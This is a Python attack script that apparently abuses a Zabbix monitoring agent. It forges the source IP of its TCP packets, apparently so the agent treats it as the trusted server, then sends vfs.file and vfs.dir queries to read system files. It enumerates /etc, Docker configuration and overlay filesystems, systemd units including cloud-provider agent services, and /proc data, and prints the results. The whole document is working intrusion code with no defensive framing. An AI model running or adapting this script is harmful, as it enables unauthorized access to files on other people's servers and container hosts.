#!/usr/bin/env python3
import json
import os
import socket
import subprocess
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))


def query(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > 10000:
        r["response"]["body"] = body[:10000] + f"...<truncated total={len(body)}>"
    return r


def main():
    print("=== HOST_ENUM_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    print("CAPS", subprocess.getoutput("grep -E '^(CapInh|CapPrm|CapEff|CapBnd|NoNewPrivs|Seccomp)' /proc/self/status"))
    print("IP_LINK", subprocess.getoutput("ip -o link"))
    print("IP_ADDR", subprocess.getoutput("ip -o addr"))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)

    client = RawTCPClient(IFACE, own_ip)
    try:
        meta_keys = [
            "vfs.file.get[/etc]",
            "vfs.file.get[/etc/docker]",
            "vfs.file.get[/etc/cron.d]",
            "vfs.file.get[/etc/zabbix]",
            "vfs.file.get[/etc/systemd/system]",
            "vfs.file.get[/var/log]",
            "vfs.file.get[/opt]",
            "vfs.file.get[/var/lib]",
            "vfs.file.get[/var/lib/docker]",
            "vfs.file.get[/var/lib/docker/rootfs/overlayfs]",
            "vfs.file.get[/var/lib/cloud]",
            "vfs.file.get[/run]",
            "vfs.file.get[/proc]",
            "vfs.file.contents[/proc/1/task/1/children]",
            "vfs.file.contents[/proc/1/task/1/comm]",
            "vfs.file.contents[/proc/1/cgroup]",
            "vfs.file.contents[/proc/sys/kernel/ns_last_pid]",
            "vfs.dir.get[/tmp]",
            "vfs.dir.get[/tmp,.*,^$,all,,0]",
            "vfs.dir.get[/usr]",
            "vfs.dir.get[/usr,.*,^$,file,,0]",
            "vfs.dir.get[/etc/docker]",
            "vfs.dir.get[/etc/docker,.*,^$,all,,0]",
        ]
        for key in meta_keys:
            r = query(client, target_ip, key, timeout=5.0 if key.startswith("vfs.dir") else 2.0)
            print("ENUM_META", json.dumps(r, ensure_ascii=False))

        overlay_hashes = [
            "6cd076f14d1fba5141a65e9eee49452a45da2a9e5b01bc65ca5b4012a66a2d8b",
            "5285fe5219861eb06e225cd21f908644436fff9eeb33155798162f6aa8b7d36a",
            "96ba7fb889d0cf571a999c1d4688921ba7442387bc365d6699b1b323c00e108f",
            "aa0e1fd0ff68166bedbb42b51bc001a1cea5efad720123402c81ab9d16de60ed",
            "d728ab710000a241127d29a2199369f4e86313f64b55184214624a9770d8d843",
        ]
        for h in overlay_hashes:
            for rel in ("etc/hostname", "etc/os-release"):
                key = f"vfs.file.contents[/var/lib/docker/rootfs/overlayfs/{h}/{rel}]"
                r = query(client, target_ip, key)
                print("ENUM_OVERLAY", json.dumps(r, ensure_ascii=False))

        unit_paths = [
            "/lib/systemd/system/docker.socket",
            "/lib/systemd/system/containerd.service",
            "/lib/systemd/system/caddy.service",
            "/lib/systemd/system/qemu-guest-agent.service",
            "/etc/systemd/system/multi-user.target.wants/docker.service",
            "/etc/systemd/system/multi-user.target.wants/zabbix-agent.service",
            "/etc/systemd/system/timeweb-agent.service",
            "/lib/systemd/system/timeweb-agent.service",
            "/etc/systemd/system/timeweb-cloud-agent.service",
            "/lib/systemd/system/timeweb-cloud-agent.service",
            "/etc/systemd/system/tw-agent.service",
            "/lib/systemd/system/tw-agent.service",
            "/etc/systemd/system/twa.service",
            "/lib/systemd/system/twa.service",
            "/etc/systemd/system/app-platform-agent.service",
            "/lib/systemd/system/app-platform-agent.service",
        ]
        for path in unit_paths:
            r = query(client, target_ip, f"vfs.file.contents[{path}]")
            print("ENUM_UNIT", json.dumps(r, ensure_ascii=False))
    finally:
        client.close()
    print("=== HOST_ENUM_DONE ===")


if __name__ == "__main__":
    main()
